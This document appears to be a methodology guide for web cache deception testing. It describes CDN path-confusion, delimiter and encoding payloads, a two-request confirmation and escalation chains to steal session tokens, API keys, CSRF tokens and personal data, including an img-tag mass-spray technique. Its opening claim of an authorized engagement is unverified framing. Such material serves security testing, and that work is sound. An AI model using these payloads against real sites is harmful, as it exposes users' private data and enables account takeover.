# Web Cache Deception — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Path Confusion** — `/account/settings/nonexistent.css` returns dynamic content but gets cached as static
2. **Delimiter Confusion** — `/profile%23.css`, `/profile%3B.css`, `/profile;.css` treated differently by CDN and origin
3. **Normalization Discrepancy** — CDN normalizes URL differently than origin server
4. **Extension-Based Caching** — CDN caches based on file extension regardless of actual content type
5. **REST API Path Appending** — `/api/user/me/anything.css` routed to `/api/user/me` by origin, cached as static by CDN
6. **Fragment Identifier in Path** — `#` encoded variants causing path confusion
7. **Dot Segment Normalization** — `/account/./settings/../settings/x.css` normalized differently
8. **Case Sensitivity Mismatch** — CDN case-insensitive, origin case-sensitive (or vice versa)
9. **Trailing Characters** — `/account/settings/..%2f..%2f.css` path traversal normalized differently
10. **Double Encoding** — `%252e%252e%252f` decoded twice by one layer but once by another

## Testing Methodology

### Step 1: Identify Caching Layer and Rules

**Detect cache presence:**
```
# Check cache headers on dynamic pages
X-Cache: HIT/MISS
CF-Cache-Status: HIT/MISS/DYNAMIC/BYPASS
Age: 0 → incrementing
Cache-Control: public, max-age=...
```

**Identify what gets cached:**
```
# Most CDNs cache by extension by default:
.css  .js  .png  .jpg  .gif  .ico  .svg  .woff  .woff2  .ttf
.eot  .otf  .pdf  .swf  .mp4  .webm  .webp  .avif
```

**Check CDN-specific cache rules:**
```
# Cloudflare: default cache extensions + Page Rules + Cache Rules
# Akamai: Property Manager file extension matching
# Fastly: VCL-defined caching rules, default: cache GET with extension
# CloudFront: Behavior path patterns (*.css, *.js, /static/*)
# Varnish: Default VCL caches based on response headers + file hints
```

### Step 2: Test Path Confusion

**Basic path confusion (append static extension):**
```
# Original URL (authenticated, dynamic):
GET /account/settings HTTP/1.1
# Returns personal data, 200 OK

# Deception attempt:
GET /account/settings/nonexistent.css HTTP/1.1
# If origin returns same dynamic content (ignores trailing path)
# AND CDN caches it (sees .css extension)
# → Victim's data cached at this URL
```

**Test multiple extensions:**
```
/account/settings/x.css
/account/settings/x.js
/account/settings/x.png
/account/settings/x.ico
/account/settings/x.svg
/account/settings/x.woff2
/account/settings/x.avif
```

### Step 3: Delimiter Confusion

**Semicolons (Java/Spring often treats as path parameter separator):**
```
/account/settings;x.css
# Spring strips everything after ; → routes to /account/settings
# CDN sees .css extension → caches
```

**URL-encoded delimiters:**
```
/account/settings%23x.css      # %23 = # (fragment)
/account/settings%3Bx.css      # %3B = ; (semicolon)
/account/settings%3Fx.css      # %3F = ? (query)
/account/settings%00x.css      # %00 = null byte
/account/settings%0Ax.css      # %0A = newline
```

**Double encoding:**
```
/account/settings%252Fx.css    # %252F → %2F → /
/account/settings%252Ex.css    # %252E → %2E → .
```

### Step 4: Normalization Discrepancy Attacks

**Dot segments (CDN normalizes, origin doesn't — or vice versa):**
```
# CDN normalizes: /account/settings/../settings/x.css → /account/settings/x.css (cached)
# Origin receives: /account/settings/../settings/x.css → routes to /account/settings

# Or reverse: CDN doesn't normalize, origin does
/static/../account/settings
# CDN: path starts with /static/ → cache
# Origin: resolves to /account/settings → returns dynamic content
```

**Backslash vs forward slash:**
```
/account/settings\x.css
/account\settings
# Some servers treat \ as / (Windows/IIS), CDN doesn't
```

**Encoded dot segments:**
```
/account/settings/%2e%2e/settings/x.css
/account/settings/..%2fsettings/x.css
/account/settings/%2e./settings/x.css
```

### Step 5: Confirm Cache Deception

**Two-request verification:**
```
Step 1: Send authenticated request (as victim):
  GET /account/settings/x.css HTTP/1.1
  Cookie: session=VICTIM_SESSION
  → Response contains victim's personal data
  → Response headers show X-Cache: MISS (now cached)

Step 2: Send unauthenticated request (as attacker):
  GET /account/settings/x.css HTTP/1.1
  (no cookies)
  → If response contains victim's personal data → CONFIRMED
  → Check X-Cache: HIT (served from cache)
```

**Practical attack flow:**
```
1. Attacker crafts URL: https://target.com/account/settings/x.css
2. Attacker sends URL to victim (social engineering, embedded image, etc.)
3. Victim clicks → their authenticated dynamic page gets cached
4. Attacker requests same URL → receives victim's cached data
```

### Step 6: REST API Cache Deception

```
# Many REST APIs ignore unknown trailing path segments
GET /api/v1/users/me/anything.css HTTP/1.1
# API routes to /api/v1/users/me → returns user data
# CDN sees .css → caches

# GraphQL endpoint (if GET supported):
GET /graphql/x.css?query={me{email,name}} HTTP/1.1

# Wildcard routes in Express/Flask:
/api/user/:id  →  /api/user/123/x.css still matches
```

### Step 7: Advanced Techniques

**Cache key normalization attacks:**
```
# CDN cache key: lowercased path
# Origin: case-sensitive
GET /Account/Settings.CSS → CDN: /account/settings.css
# Cache hit for: GET /account/settings.css
# But origin routed to /Account/Settings.CSS → different handler
```

**Token/CSRF in cached response:**
```
# If page contains CSRF token or session-bound data
# Cached version leaks victim's CSRF token to attacker
# Chain: cache deception → CSRF token theft → CSRF attack
```

**API key in cached response:**
```
# Dashboard pages with API keys displayed
/dashboard/api-keys/x.css
# If origin returns API keys page → cached → leaked
```

**Cloudflare-specific:**
```
# CF Workers can override cache behavior
# Check cf-cache-status: DYNAMIC vs HIT
# Page Rules with "Cache Level: Cache Everything" on dynamic paths
# Browser TTL vs Edge TTL mismatches
```

**Akamai-specific:**
```
# Akamai caches based on extension in Property Manager
# SureRoute and Advanced Metadata can alter cache keys
# Check X-True-Cache-Key for exact key structure
# "Cache ID Modification" features add complexity
```

### Step 8: Escalation

**Cache Deception → Account Takeover:**
1. Trick victim into visiting `/account/settings/x.css`
2. Cache captures their session token / API key / password reset token
3. Attacker retrieves cached response → extracts credentials

**Cache Deception → Data Exfiltration:**
1. Target pages with PII: `/profile/x.css`, `/billing/x.css`, `/messages/x.css`
2. Each page cached independently
3. Attacker harvests all cached sensitive data

**Cache Deception → CSRF Token Theft → CSRF:**
1. Cache page containing CSRF token
2. Extract token from cached response
3. Use token in CSRF attack against victim

**Mass exploitation:**
```
# If CDN caches per-user variant (Vary: Cookie or similar)
# Need per-victim URL to trigger caching
# Spray via img tag: <img src="https://target.com/settings/x.css">
# Victim's browser makes authenticated request → cached
```

## Tools
- Burp Suite — manual testing with Repeater
- Web Cache Deception Scanner (custom scripts)
- Param Miner — detecting cache key differences
- CDN fingerprinting tools

## References
- Omer Gil, "Web Cache Deception Attack" (original research, 2017)
- PortSwigger, "Web Cache Deception" (labs and research)
- Cloudflare/Akamai-specific cache deception techniques from real-world bounty reports
- 21 cache-related writeups catalogued from bug bounty reports
